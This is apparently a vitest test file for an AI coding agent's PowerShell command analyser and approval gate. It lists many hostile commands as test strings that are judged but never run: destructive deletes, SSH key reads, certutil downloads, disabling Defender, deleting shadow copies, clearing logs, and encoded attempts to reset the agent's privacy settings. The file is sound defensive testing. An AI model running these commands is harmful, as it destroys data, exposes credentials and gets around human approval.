import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest";
import {
  analyzePowerShell,
  disposePowerShellParser,
  prepareShellCommand,
  shellAnalysis,
  type PsCommand,
  type PsParseResult,
} from "../src/powershell-analysis.ts";
import { resetPowerShellCache } from "../src/shell.ts";
import { matchHardGate, requiresApprovalForToolClass } from "../src/tool-permissions.ts";
import { BashJobManager } from "../src/tools/bash-tool.ts";
import { EvalKernelManager } from "../src/tools/eval-tool.ts";

const workspace = path.resolve(import.meta.dirname, "..");

const request = (mode: "auto" | "turbo", command: string) => ({
  mode,
  toolClass: "exec" as const,
  toolName: "bash",
  cwd: workspace,
  allowedWriteRoots: [],
  input: { command },
});

/** Stands in for the parser process, so the judgement runs without PowerShell. */
const parsed =
  (...commands: [name: string | null, ...args: PsCommand["args"][number][]][]) =>
  async (): Promise<PsParseResult> => ({
    flags: [],
    commands: commands.map(([n, ...args]) => ({ n, args, expression: false, pipe: false, redirs: [] })),
  });

describe("PowerShell translation", () => {
  it("presents deletes and secret reads to the existing checks", async () => {
    const remove = await analyzePowerShell(
      "",
      parsed(["Remove-Item", { p: "Recurse" }, { p: "Force" }, { v: ["\\mira-outside\\victim"] }]),
    );
    expect(remove).toEqual({ text: "rm -r -f '/mira-outside/victim'" });

    const read = await analyzePowerShell("", parsed(["Get-Content", { v: ["~\\.ssh\\id_rsa"] }]));
    expect(read).toEqual({ text: "cat '~/.ssh/id_rsa'" });

    // On Windows the gates parse their input as PowerShell; the real-parser cases cover that side.
    if (process.platform !== "win32") {
      expect(matchHardGate(request("auto", remove.text)).category).toBe("outside-delete");
      expect(matchHardGate(request("auto", read.text)).category).toBe("secret-read");
    }
  });

  it("binds colon values to their parameter and rejects unused positionals", async () => {
    const colon = await analyzePowerShell(
      "",
      parsed(
        ["Remove-Item", { p: "Recurse" }, { p: "Confirm", a: { v: ["$false"] } }, { v: ["\\outside"] }],
        ["Get-Content", { p: "Raw", a: { v: ["$true"] } }, { v: ["a.txt"] }],
        ["New-Item", { p: "Name" }, { v: ["a"] }, { v: ["\\outside"] }],
      ),
    );
    expect(colon).toEqual({ text: "rm -r '/outside' ; cat 'a.txt' ; tee '/outside/a'" });

    for (const parse of [
      parsed(["Remove-Item", { v: ["a"] }, { v: ["b"] }]),
      parsed(["Set-Content", { p: "Path" }, { v: ["a"] }, { p: "Value" }, { v: ["x"] }, { v: ["y"] }]),
    ]) {
      expect((await analyzePowerShell("", parse)).unverifiable).toContain("positional");
    }
  });

  it("presents writes, moves and copies with their destinations", async () => {
    const result = await analyzePowerShell(
      "",
      parsed(
        ["Set-Content", { p: "Path" }, { v: ["a.txt"] }, { p: "Value" }, { v: ["x"] }],
        ["Out-File", { p: "FilePath" }, { v: ["b.txt"] }],
        ["Move-Item", { v: ["a.txt"] }, { v: ["\\outside\\a.txt"] }],
        ["Copy-Item", { v: ["b.txt"] }, { p: "Destination" }, { v: ["\\outside\\b.txt"] }],
      ),
    );
    expect(result).toEqual({
      text: "tee 'a.txt' ; tee 'b.txt' ; mv 'a.txt' '/outside/a.txt' ; cp 'b.txt' '/outside/b.txt'",
    });
  });

  it.each([
    ["parser unavailable", async () => null],
    ["syntax error", async (): Promise<PsParseResult> => ({ flags: ["parse-error"], commands: [] })],
    ["runtime command name", parsed([null])],
    ["runtime path", parsed(["Remove-Item", { d: true }])],
    ["Invoke-Expression", parsed(["Invoke-Expression", { d: true }])],
    ["Start-Process", parsed(["Start-Process", { v: ["notepad"] }])],
    ["execution policy", parsed(["Set-ExecutionPolicy", { v: ["Bypass"] }])],
    ["registry", parsed(["Remove-Item", { v: ["HKCU:\\Software\\x"] }])],
    ["cmd", parsed(["cmd", { v: ["/c"] }, { v: ["rd /s /q x"] }])],
  ])("never treats %s as verified", async (_, parse) => {
    expect((await analyzePowerShell("x", parse)).unverifiable).toBeDefined();
  });
});

/** One case per review requirement: [label, command name, arguments]. */
const UNVERIFIED_CASES: [string, ...Parameters<typeof parsed>[0]][] = [
  ["unknown cmdlet Clear-Item", "Clear-Item", { v: ["x"] }],
  ["unknown cmdlet Set-Acl", "Set-Acl", { v: ["x"] }],
  ["unknown cmdlet Stop-Service", "Stop-Service", { v: ["x"] }],
  ["unknown cmdlet Set-MpPreference", "Set-MpPreference", { p: "DisableRealtimeMonitoring" }, { v: ["$true"] }],
  ["unknown cmdlet Expand-Archive", "Expand-Archive", { p: "DestinationPath" }, { v: ["C:\\outside"] }],
  ["qualified unknown cmdlet", "Storage\\Remove-Partition"],
  ["cmdlet-named script", ".\\Remove-Item.ps1"],
  ["cmd by full path", "C:\\Windows\\System32\\cmd", { v: ["/c"] }, { v: ["rd /s /q C:\\outside"] }],
  ["powershell by full path", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell", { p: "c" }, { v: ["x"] }],
  ["unknown provider", "Remove-Item", { v: ["Other::C:\\outside"] }],
  ["device path", "Remove-Item", { v: ["\\\\.\\PhysicalDrive0"] }],
  ["robocopy /MIR", "robocopy", { v: ["empty"] }, { v: ["C:\\outside"] }, { v: ["/MIR"] }],
  ["diskpart", "diskpart", { v: ["/s"] }, { v: ["x.txt"] }],
  ["sc.exe delete", "sc.exe", { v: ["delete"] }, { v: ["x"] }],
  ["net user /add", "net", { v: ["user"] }, { v: ["x"] }, { v: ["/add"] }],
  ["icacls /grant", "icacls", { v: ["."] }, { v: ["/grant"] }, { v: ["x:F"] }],
  ["certutil -urlcache", "certutil", { p: "urlcache" }, { v: ["http://x"] }],
  ["msiexec", "msiexec", { v: ["/i"] }, { v: ["x.msi"] }],
  ["unknown parameter", "Remove-Item", { p: "Bogus" }, { v: ["x"] }],
];

describe("PowerShell review cases", () => {
  it.each(UNVERIFIED_CASES)("marks %s unverifiable", async (_, ...command) => {
    expect((await analyzePowerShell("x", parsed(command))).unverifiable).toBeDefined();
  });

  it.each([
    ["FileSystem:: prefix", "FileSystem::C:\\outside", "'C:/outside'"],
    ["qualified provider prefix", "Microsoft.PowerShell.Core\\FileSystem::C:\\outside", "'C:/outside'"],
    ["long path prefix", "\\\\?\\C:\\outside", "'C:/outside'"],
    ["UNC path", "\\\\server\\share\\x", "'//server/share/x'"],
  ])("restores the %s", async (_, input, expected) => {
    expect(await analyzePowerShell("x", parsed(["Remove-Item", { v: [input] }]))).toEqual({
      text: `rm ${expected}`,
    });
  });

  it("keeps paths that the secret check needs", async () => {
    for (const name of ["Get-Item", "Resolve-Path", "Format-Hex", "Compare-Object"]) {
      expect((await analyzePowerShell("x", parsed([name, { v: [".env"] }]))).text).toBe("cat '.env'");
    }
  });

  it("accepts read-only forms and common parameter abbreviations", async () => {
    const result = await analyzePowerShell(
      "x",
      parsed(
        ["Get-ChildItem", { p: "r" }, { p: "filt" }, { v: ["*.ts"] }],
        ["Get-Content", { p: "Raw" }, { p: "ea" }, { v: ["SilentlyContinue"] }, { v: ["a"] }],
        ["sc.exe", { v: ["query"] }],
        ["net", { v: ["view"] }],
        [".\\build.ps1"],
        ["npm.cmd", { v: ["test"] }],
      ),
    );
    expect(result.unverifiable).toBeUndefined();
    expect(result.text).toBe("ls ; cat 'a' ; sc query ; net view ; './build.ps1' ; npm test");
  });
});

const windows = process.platform === "win32";
const hosts = windows
  ? [
      ["PowerShell 7", path.join(process.env.ProgramFiles ?? "C:\\Program Files", "PowerShell", "7", "pwsh.exe")],
      [
        "Windows PowerShell 5.1",
        path.join(process.env.SystemRoot ?? "C:\\Windows", "System32", "WindowsPowerShell", "v1.0", "powershell.exe"),
      ],
    ]
  : [];

const text = (result: { content: readonly { type: string; text?: string }[] }): string =>
  result.content.map((part) => part.text ?? "").join("");

describe.runIf(windows).each(hosts)("%s", (_, executable) => {
  const scratch = fs.mkdtempSync(path.join(os.tmpdir(), "mira ps "));
  const jobs: BashJobManager[] = [];

  beforeAll(() => {
    vi.stubEnv("MIRA_POWERSHELL", executable);
    resetPowerShellCache();
    disposePowerShellParser();
  });

  afterAll(() => {
    vi.unstubAllEnvs();
    resetPowerShellCache();
    disposePowerShellParser();
    fs.rmSync(scratch, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  });

  afterEach(() => {
    for (const manager of jobs.splice(0)) manager.disposeAll();
  });

  const run = (command: string, extra: Record<string, unknown> = {}) => {
    const manager = new BashJobManager();
    jobs.push(manager);
    return manager.execute({ command, timeout: 60, ...extra }, { cwd: scratch, metadata: { sessionId: "ps" } });
  };

  /** Spawns a grandchild that records its pid, then waits on it. */
  const spawnGrandchild = (pidFile: string): string => {
    // A script file: 5.1 and 7 pass embedded double quotes to native programs differently.
    const script = path.join(scratch, "grandchild.cjs");
    fs.writeFileSync(
      script,
      "require('node:fs').writeFileSync(process.argv[2], String(process.pid)); setInterval(() => {}, 1000);",
    );
    return `& '${process.execPath}' '${script}' '${pidFile}'`;
  };

  const expectDead = async (pidFile: string): Promise<void> => {
    const pid = Number(fs.readFileSync(pidFile, "utf8"));
    await vi.waitFor(() => expect(() => process.kill(pid, 0)).toThrow(), { timeout: 10_000 });
  };

  it("runs commands with Chinese output, quotes and paths with spaces", async () => {
    const result = await run(
      "Set-Content -LiteralPath '.\\a file.txt' -Value 'say \"中文\"' -Encoding UTF8; Get-Content -Encoding UTF8 '.\\a file.txt'",
    );
    expect(result.isError).toBeFalsy();
    expect(text(result)).toContain('say "中文"');
  }, 60_000);

  it("reports the exit code of an external program", async () => {
    const result = await run("cmd /c exit 3");
    expect(text(result)).toContain("(exit code 3)");
  }, 60_000);

  it("runs a background job and reports its completion", async () => {
    const manager = new BashJobManager();
    jobs.push(manager);
    const finished: string[] = [];
    manager.onNotification((event) => {
      if (event.reason === "completed") finished.push(event.job.outputTail);
    });
    await manager.execute(
      { command: "Write-Output 'background 完成'", async: true },
      { cwd: scratch, metadata: { sessionId: "ps" } },
    );
    await vi.waitFor(() => expect(finished.join("")).toContain("background 完成"), { timeout: 30_000 });
  }, 60_000);

  it("kills the whole tree when the job is disposed", async () => {
    const pidFile = path.join(scratch, "dispose.pid");
    await run(spawnGrandchild(pidFile), { async: true });
    await vi.waitFor(() => expect(fs.readFileSync(pidFile, "utf8")).not.toBe(""), { timeout: 30_000 });
    for (const manager of jobs.splice(0)) manager.disposeAll();
    await expectDead(pidFile);
  }, 60_000);

  it.each(["bun", "python"])("runs eval %s sh() through PowerShell and kills the tree on timeout", async (lang) => {
    const kernels = new EvalKernelManager();
    try {
      const pidFile = path.join(scratch, `${lang}.pid`);
      const cell = (command: string, timeout: number) =>
        lang === "bun"
          ? `const out = sh(${JSON.stringify(command)}, ${timeout}); return out;`
          : `print(sh(${JSON.stringify(command)}, timeout=${timeout}))`;
      const ok = await kernels.execute(
        { lang, code: cell("Write-Output '内核 中文'", 60), timeout: 90 },
        { cwd: scratch },
      );
      expect(text(ok)).toContain("内核 中文");
      const slow = await kernels.execute(
        { lang, code: cell(spawnGrandchild(pidFile), 15), timeout: 90 },
        { cwd: scratch },
      );
      expect(slow.isError).toBe(true);
      await expectDead(pidFile);
    } finally {
      kernels.disposeAll();
    }
  }, 120_000);

  // Judged only: none of these is ever executed.
  it.each([
    "Remove-Item -Recurse -Force C:\\mira-outside",
    "rm -r -fo C:\\mira-outside",
    "ri C:\\mira-outside -Recurse",
    "Get-Content ~\\.ssh\\id_rsa",
    "gc ~\\.ssh\\id_rsa",
    "type $env:USERPROFILE\\.ssh\\id_rsa",
    "Invoke-Expression $payload",
    "iex (Get-Content x.ps1 -Raw)",
    "powershell -EncodedCommand UgBlAG0AbwB2AGUALQBJAHQAZQBtACAAeAA=",
    "Start-Process notepad",
    "Set-ItemProperty -Path HKCU:\\Software\\x -Name y -Value 1",
    "Set-ExecutionPolicy Bypass -Scope CurrentUser",
    "cmd /c \"rd /s /q C:\\mira-outside\"",
    "powershell -c \"Remove-Item -Recurse C:\\mira-outside\"",
    "bash -c 'rm -rf /mira-outside'",
    "& $command",
    "[System.IO.File]::Delete('C:\\mira-outside')",
    "Remove-Item (Join-Path $x y)",
    "if (",
    "Remove-Item -Recurse FileSystem::C:\\mira-outside",
    "Remove-Item -Recurse Microsoft.PowerShell.Core\\FileSystem::C:\\mira-outside",
    "Remove-Item -Recurse \\\\?\\C:\\mira-outside",
    "Remove-Item -Recurse \\\\server\\share\\mira-outside",
    "C:\\Windows\\System32\\cmd /c \"rd /s /q C:\\mira-outside\"",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell -c \"Remove-Item -Recurse C:\\mira-outside\"",
    "Clear-Item C:\\mira-outside\\a",
    "Set-Acl C:\\mira-outside $acl",
    "Stop-Service Spooler",
    "Remove-Partition -DiskNumber 0 -PartitionNumber 1",
    "Set-MpPreference -DisableRealtimeMonitoring $true",
    "Microsoft.PowerShell.Archive\\Expand-Archive a.zip -DestinationPath C:\\mira-outside",
    "Expand-Archive a.zip -DestinationPath C:\\mira-outside",
    "Format-Hex ~\\.ssh\\id_rsa",
    "Get-Item ~\\.ssh\\id_rsa",
    "Resolve-Path ~\\.ssh\\id_rsa",
    "robocopy empty C:\\mira-outside /MIR",
    "diskpart /s x.txt",
    "bcdedit /set testsigning on",
    "vssadmin delete shadows /all",
    "takeown /f C:\\Windows",
    "icacls C:\\Windows /grant Everyone:F",
    "certutil -urlcache -f http://example.com/a a.exe",
    "Get-Process | Select-Object @{n='x';e={ Remove-Item -Recurse C:\\mira-outside }}",
    "Get-ChildItem -Bogus C:\\mira-outside",
    "Remove-Item -Recurse -Force -Confirm:$false C:\\mira-outside",
    "Get-Content -Raw:$true ~\\.ssh\\id_rsa",
    "Remove-Item a.txt C:\\mira-outside",
    "Get-Content package.json C:\\mira-outside",
    "Set-Location src extra",
    "Remove-Item -Confirm $false a.txt",
  ])("requires approval for %s", async (command) => {
    await prepareShellCommand(command);
    expect(requiresApprovalForToolClass(request("auto", command))).toBe(true);
  }, 30_000);

  it.each([
    ["Set-Content C:\\outside\\a.txt x", "tee 'C:/outside/a.txt'"],
    ["'x' | Out-File C:\\outside\\a.txt", "tee 'C:/outside/a.txt'"],
    ["mi a.txt C:\\outside\\a.txt", "mv 'a.txt' 'C:/outside/a.txt'"],
    ["cpi a.txt -Destination C:\\outside\\a.txt", "cp 'a.txt' 'C:/outside/a.txt'"],
    ["Write-Output x > C:\\outside\\a.txt", "> 'C:/outside/a.txt'"],
    ["New-Item -Name a C:\\outside", "tee 'C:/outside/a'"],
  ])("exposes the write target of %s", async (command, expected) => {
    await prepareShellCommand(command);
    expect(shellAnalysis(command).text).toContain(expected);
  }, 30_000);

  it.each([
    ["Remove-Item -Recurse -Force C:\\mira-outside", "outside-delete"],
    ["gc ~\\.ssh\\id_rsa", "secret-read"],
    ["Remove-Item -Recurse -Force -Confirm:$false C:\\mira-outside", "outside-delete"],
    ["Get-Content -Raw:$true ~\\.ssh\\id_rsa", "secret-read"],
    [".\\deploy.ps1", "publish-release-deploy"],
  ])("classifies %s", async (command, category) => {
    await prepareShellCommand(command);
    expect(shellAnalysis(command).unverifiable).toBeUndefined();
    expect(matchHardGate(request("auto", command)).category).toBe(category);
  }, 30_000);

  it.each([
    "Set-Content alias:git evil",
    "Set-Content function:foo evil",
    "Set-Content env:PATH evil",
    "Remove-Item -Recurse Temp:\\x",
    "Set-Content mydrive:\\x evil",
    "Set-Content a.txt:stream evil",
    "Write-Output x > env:PATH",
    "netsh advfirewall set allprofiles state off",
    "wsl --unregister Ubuntu",
    "wsl ls",
    "forfiles /p C:\\mira-outside /c \"cmd /c del @path\"",
    "wevtutil cl System",
    "fsutil file setzerodata offset=0 length=1 x",
    "dism /online /disable-feature /featurename:x",
    "setx PATH x",
    ...["pnputil", "reagentc", "wbadmin", "auditpol", "secedit", "cmdkey", "mountvol", "subst",
      "installutil", "regasm", "odbcconf", "psexec", "at", "logoff"].map((name) => `${name} x`),
  ])("requires approval in auto for %s", async (command) => {
    await prepareShellCommand(command);
    expect(shellAnalysis(command).unverifiable).toBeDefined();
    expect(requiresApprovalForToolClass(request("auto", command))).toBe(true);
  }, 30_000);

  // `D:` alone is that drive's current directory: the workspace root on its own drive.
  const drive = path.parse(workspace).root.slice(0, 2);
  it.each([drive, `${drive}..`, "Q:", "Q:foo"].map((target) => `Remove-Item -Recurse -Force ${target}`))(
    "gates the drive-relative delete %s",
    async (command) => {
    await prepareShellCommand(command);
    expect(shellAnalysis(command).unverifiable).toBeUndefined();
    expect(matchHardGate(request("auto", command)).category).toBe("outside-delete");
    expect(requiresApprovalForToolClass(request("auto", command))).toBe(true);
  }, 30_000);

  it.each([
    "mira privacy reset",
    "& $mira privacy reset",
    "Start-Process mira -ArgumentList 'privacy set --no-enabled'",
    "Invoke-Expression 'mira privacy reset'",
    `powershell -EncodedCommand ${Buffer.from("mira privacy reset", "utf16le").toString("base64")}`,
    "[IO.File]::Delete(\"$HOME\\.mira\\config.yml\")",
    "Set-Content $env:USERPROFILE\\.mira\\config.yml x",
    "Remove-Item -Recurse $env:MIRA_HOME\\privacy",
    "cd $HOME\\.mira; Set-Content $name x",
  ])("keeps privacy protection in turbo for %s", async (command) => {
    await prepareShellCommand(command);
    expect(requiresApprovalForToolClass(request("turbo", command))).toBe(true);
  }, 30_000);

  it.each([
    "Expand-Archive a.zip -DestinationPath out",
    "Start-Process notepad",
    "[Math]::Round(1.5)",
    "Get-Content config.yml | ForEach-Object { $_.Trim() }",
    "Set-Content env:PATH x",
    "& $command",
  ])("does not prompt in turbo for %s", async (command) => {
    await prepareShellCommand(command);
    expect(requiresApprovalForToolClass(request("turbo", command))).toBe(false);
  }, 30_000);

  it("lets ordinary commands run without approval", async () => {
    for (const command of [
      "netsh advfirewall show allprofiles",
      "wsl --list --verbose",
      "wsl -l -v",
      "wevtutil qe System /c:1",
      "fsutil fsinfo drives",
      "dism /online /get-features",
      // Ending a process is not gated for POSIX `kill` either.
      "taskkill /F /PID 1234",
      "git show HEAD:package.json",
      "git status",
      "bun run check",
      "npm test",
      "node --version",
      "dotnet build",
      "Get-ChildItem | Select-Object Name",
      "Get-ChildItem -Recurse -Filter *.ts",
      "ls -r -ea SilentlyContinue",
      "Get-Content package.json -Raw",
      "Get-Content -TotalCount 5 package.json | Measure-Object",
      "Get-Item package.json",
      "Test-Path src",
      "Get-Process | Where-Object CPU -gt 1 | Sort-Object CPU",
      "certutil -hashfile package.json SHA256",
      "sc.exe query",
      ".\\build.ps1",
      "Write-Output '中文'",
    ]) {
      await prepareShellCommand(command);
      expect(shellAnalysis(command).unverifiable).toBeUndefined();
      expect([command, requiresApprovalForToolClass(request("auto", command))]).toEqual([command, false]);
    }
  }, 30_000);
});
